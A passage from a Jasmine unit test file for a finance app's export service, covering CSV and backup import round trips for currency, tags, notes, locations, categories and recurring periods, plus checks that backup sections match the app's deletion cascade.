      expect(result[0].categoryId).toBe('other_expense');
    });

    it('round-trips the details a backup row carries', () => {
      const raw = [{
        description: 'Fruit',
        amount: 12.5,
        date: new Date(2026, 5, 1),
        type: 'expense' as const,
        currency: 'JPY',
        categoryId: 'food_groceries',
        note: 'weekly shop',
        tags: ['groceries', 'reimbursable'],
        location: { name: 'Aoyama Market', lat: 35.66, lng: 139.71 },
        isRecurring: false,
        period: 'monthly' as const,
      }];

      const result = service.parseImportedData(raw, 'USD');

      expect(result[0].currency).toBe('JPY');
      expect(result[0].categoryId).toBe('food_groceries');
      expect(result[0].note).toBe('weekly shop');
      expect(result[0].tags).toEqual(['groceries', 'reimbursable']);
      expect(result[0].location).toEqual({ name: 'Aoyama Market', lat: 35.66, lng: 139.71 });
      expect(result[0].period).toBe('monthly');
      expect(result[0].amount).withContext('a legacy fractional yen row is written whole on re-import').toBe(13);
    });

    it('should use absolute value for amount', () => {
      const raw = [
        { description: 'Test', amount: -100, date: new Date() }
      ];

      const result = service.parseImportedData(raw, 'USD');
      expect(result[0].amount).toBe(100);
    });

    it('should infer type from amount if not provided', () => {
      const rawPositive = [{ description: 'Income', amount: 100, date: new Date() }];
      const rawNegative = [{ description: 'Expense', amount: -50, date: new Date() }];

      const resultPositive = service.parseImportedData(rawPositive, 'USD');
      const resultNegative = service.parseImportedData(rawNegative, 'USD');

      expect(resultPositive[0].type).toBe('income');
      expect(resultNegative[0].type).toBe('expense');
    });

    it('keeps an unlabelled row out of the account currency only when it has one', () => {
      const raw = [
        { description: 'Bank row', amount: 100, date: new Date() },
        { description: 'Backup row', amount: 100, date: new Date(), currency: 'JPY' }
      ];

      const result = service.parseImportedData(raw, 'THB');

      expect(result[0].currency).toBe('THB');
      expect(result[1].currency).toBe('JPY');
    });
  });

  describe('CSV currency round trip', () => {
    function csvFile(text: string): File {
      return new File([text], 'transactions.csv', { type: 'text/csv' });
    }

    it('reads the Currency column that exportToCSV writes', async () => {
      const text = 'Date,Type,Category,Amount,Currency\n2026-06-01,expense,Food,1200,THB\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].currency).toBe('THB');
      expect(service.parseImportedData(result, 'USD')[0].currency).toBe('THB');
    });

    it('falls back to the account currency when the column is absent', async () => {
      const text = 'Date,Description,Amount\n2026-06-01,Coffee,4.50\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].currency).toBeUndefined();
      expect(service.parseImportedData(result, 'THB')[0].currency).toBe('THB');
    });

    it('ignores a currency value that is not a real code', async () => {
      const text = 'Date,Description,Amount,Currency\n2026-06-01,Coffee,4.50,dollars\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].currency).toBeUndefined();
      expect(service.parseImportedData(result, 'THB')[0].currency).toBe('THB');
    });
  });

  describe('CSV round trip', () => {
    function csvFile(text: string): File {
      return new File([text], 'transactions.csv', { type: 'text/csv' });
    }

    async function reimport(transactions: Parameters<ExportService['exportToCSV']>[0]) {
      const blob = service.exportToCSV(transactions);
      return service.importFromCSV(csvFile(await blob.text()));
    }

    it('round-trips a description holding a comma, a quote, a newline and a leading equals', async () => {
      const description = '=SUM(A1,A2) "net", after\ndiscount';

      const result = await reimport([createTransaction({ description })]);

      expect(result.length).toBe(1);
      expect(result[0].description).toBe(description);
    });

    it('reads a category the account no longer has back onto its type\'s catch-all', async () => {
      const result = await reimport([createTransaction({ categoryId: 'gone' })]);

      expect(result[0].category).toBe('不明');
      expect(result[0].categoryId).toBeUndefined();
      expect(service.parseImportedData(result, 'USD')[0].categoryId).toBe('other_expense');
    });

    it('round-trips a description that begins with an apostrophe', async () => {
      const result = await reimport([createTransaction({ description: "'til payday" })]);

      expect(result[0].description).toBe("'til payday");
    });

    it('reads a file whose rows end with CRLF', async () => {
      const text = 'Date,Description,Amount\r\n2026-06-01,Coffee,4.50\r\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result.length).toBe(1);
      expect(result[0].description).toBe('Coffee');
    });

    it('reads the Period and Recurring columns that exportToCSV writes', async () => {
      const result = await reimport([createTransaction({
        period: 'monthly',
        isRecurring: true
      })]);

      expect(result[0].period).toBe('monthly');
      expect(result[0].isRecurring).toBeTrue();
      expect(service.parseImportedData(result, 'USD')[0].period).toBe('monthly');
    });

    it('reads back the Note, Tags and Location columns that exportToCSV writes', async () => {
      const result = await reimport([createTransaction({
        note: 'client dinner',
        tags: ['work', 'tax 2026'],
        location: { name: 'Berlin Mitte', lat: 52.52, lng: 13.4 }
      })]);

      expect(result[0].note).toBe('client dinner');
      expect(result[0].tags).toEqual(['work', 'tax 2026']);
      expect(result[0].location).toEqual({ name: 'Berlin Mitte' });

      const dto = service.parseImportedData(result, 'USD')[0];
      expect(dto.note).toBe('client dinner');
      expect(dto.tags).toEqual(['work', 'tax 2026']);
      expect(dto.location).toEqual({ name: 'Berlin Mitte' });
    });

    it('round-trips a tag containing a comma', async () => {
      const result = await reimport([createTransaction({ tags: ['a,b', 'c'] })]);

      expect(result[0].tags).toEqual(['a,b', 'c']);
    });

    it("a tag containing '; ' survives export and import as one tag", async () => {
      const result = await reimport([createTransaction({ tags: ['a; b', 'c'] })]);

      expect(result[0].tags).toEqual(['a; b', 'c']);
    });

    it('a tag spelled as a JSON array survives export and import as one tag', async () => {
      const result = await reimport([createTransaction({ tags: ['["x","y"]'] })]);

      expect(result[0].tags).toEqual(['["x","y"]']);
    });

    it('a file in the previous format keeps its tags', async () => {
      const text = 'Date,Description,Amount,Tags\n2026-06-01,Coffee,4.50,x; y\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].tags).toEqual(['x', 'y']);
    });

    it('normalizes the tags a hand-edited file spells twice', async () => {
      const text = 'Date,Description,Amount,Tags\n2026-06-01,Coffee,4.50,Coffee; coffee\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].tags).toEqual(['coffee']);
    });

    it('leaves note, tags and location unset when the file has no such columns', async () => {
      const text = 'Date,Description,Amount\n2026-06-01,Coffee,4.50\n';

      const result = await service.importFromCSV(csvFile(text));

      expect('note' in result[0]).toBeFalse();
      expect('tags' in result[0]).toBeFalse();
      expect('location' in result[0]).toBeFalse();
    });

    it('leaves note, tags and location unset on empty cells', async () => {
      const text = 'Date,Description,Amount,Note,Tags,Location\n'
        + '2026-06-01,Coffee,4.50,, ,  \n';

      const result = await service.importFromCSV(csvFile(text));

      expect('note' in result[0]).toBeFalse();
      expect('tags' in result[0]).toBeFalse();
      expect('location' in result[0]).toBeFalse();
    });

    it('imports a file written before the Period column existed', async () => {
      const text = 'Date,Type,Category,Description,Amount,Currency,Amount (Base),Note,Tags,Location\n'
        + '2026-06-01,expense,Food,Coffee,4.50,USD,4.50,,,\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result.length).toBe(1);
      expect(result[0].description).toBe('Coffee');
      expect(result[0].period).toBeUndefined();
    });

    it('drops a period value the app does not know', async () => {
      const text = 'Date,Description,Amount,Period\n2026-06-01,Coffee,4.50,quarterly\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].period).toBeUndefined();
      expect(service.parseImportedData(result, 'USD')[0].period).toBeUndefined();
    });

    it('ignores a Statement Period column a bank CSV carries', async () => {
      const text = 'Date,Description,Amount,Statement Period\n2026-06-01,Coffee,4.50,2024-01 to 2024-02\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result.length).toBe(1);
      expect(result[0].period).toBeUndefined();
    });

    it("export then import restores every row's category", async () => {
      const result = await reimport([
        createTransaction({ type: 'expense' }),
        createTransaction({ type: 'income' }),
      ]);

      const expenseRow = result.find(r => r.type === 'expense');
      const incomeRow = result.find(r => r.type === 'income');
      expect(expenseRow?.categoryId).toBe('food_restaurants');
      expect(incomeRow?.categoryId).toBe('employment_salary');
    });

    it('a file without a Category column imports as before', async () => {
      const text = 'Date,Description,Amount\n2026-06-01,Coffee,4.50\n';

      const result = await service.importFromCSV(csvFile(text));

      expect(result[0].category).toBeUndefined();
      expect(result[0].categoryId).toBeUndefined();
    });

    it("parseImportedData hands the DTO the file's category, and an unmatched row its type's catch-all", async () => {
      const text = 'Date,Type,Category,Amount\n'
        + '2026-06-01,expense,Restaurants,12\n'
        + '2026-06-02,expense,Nonexistent,8\n';

      const result = await service.importFromCSV(csvFile(text));
      const dtos = service.parseImportedData(result, 'USD');

      expect(dtos[0].categoryId).toBe('food_restaurants');
      expect(dtos[1].categoryId).toBe('other_expense');
    });
  });

  describe('downloadBlob', () => {
    it('should create download link', () => {
      const blob = new Blob(['test'], { type: 'text/plain' });

      const createElementSpy = spyOn(document, 'createElement').and.callThrough();
      const appendChildSpy = spyOn(document.body, 'appendChild').and.callThrough();
      const removeChildSpy = spyOn(document.body, 'removeChild').and.callThrough();

      service.downloadBlob(blob, 'test.txt');

      expect(createElementSpy).toHaveBeenCalledWith('a');
      expect(appendChildSpy).toHaveBeenCalled();
      expect(removeChildSpy).toHaveBeenCalled();
    });
  });
});

describe('the backup and the deletion cascade', () => {
  const steps = new Set<string>(DELETION_STEPS);
  const storedKinds = DELETION_STEPS.filter(step => !(step in NOT_A_RECORD_KIND));

  it('gives every stored kind either a section or a stated reason for not having one', () => {
    const sections = new Set<string>(BACKUP_SECTIONS);
    const orphaned = storedKinds.filter(
      step => !sections.has(step) && !(step in NOT_IN_BACKUP)
    );

    expect(orphaned)
      .withContext(
        `Add these to BACKUP_SECTIONS, or to NOT_IN_BACKUP with a reason: ${orphaned.join(', ')}`
      )
      .toEqual([]);
  });

  it('does not both carry a kind and excuse it', () => {
    const both = BACKUP_SECTIONS.filter(section => section in NOT_IN_BACKUP);

    expect(both).toEqual([]);
  });

  it('excuses only kinds the cascade actually erases', () => {
    const unknown = Object.keys(NOT_IN_BACKUP).filter(step => !steps.has(step));

    expect(unknown).toEqual([]);
  });

  it('gives every excused kind a non-empty reason', () => {
    for (const [step, reason] of Object.entries(NOT_IN_BACKUP)) {
      expect(reason.trim().length)
        .withContext(`${step} needs a reason`)
        .toBeGreaterThan(0);
    }
  });

  it('carries no section the cascade does not erase', () => {
    const unknown = BACKUP_SECTIONS.filter(section => !steps.has(section));

    expect(unknown).toEqual([]);
  });

  it('lists each section once', () => {
    expect(new Set<string>(BACKUP_SECTIONS).size).toBe(BACKUP_SECTIONS.length);
  });

  it('covers eleven of the fourteen stored kinds at 1.5', () => {
    expect(storedKinds.length).toBe(14);
    expect(BACKUP_SECTIONS.length).toBe(11);
    expect(Object.keys(NOT_IN_BACKUP).length).toBe(3);
  });
});
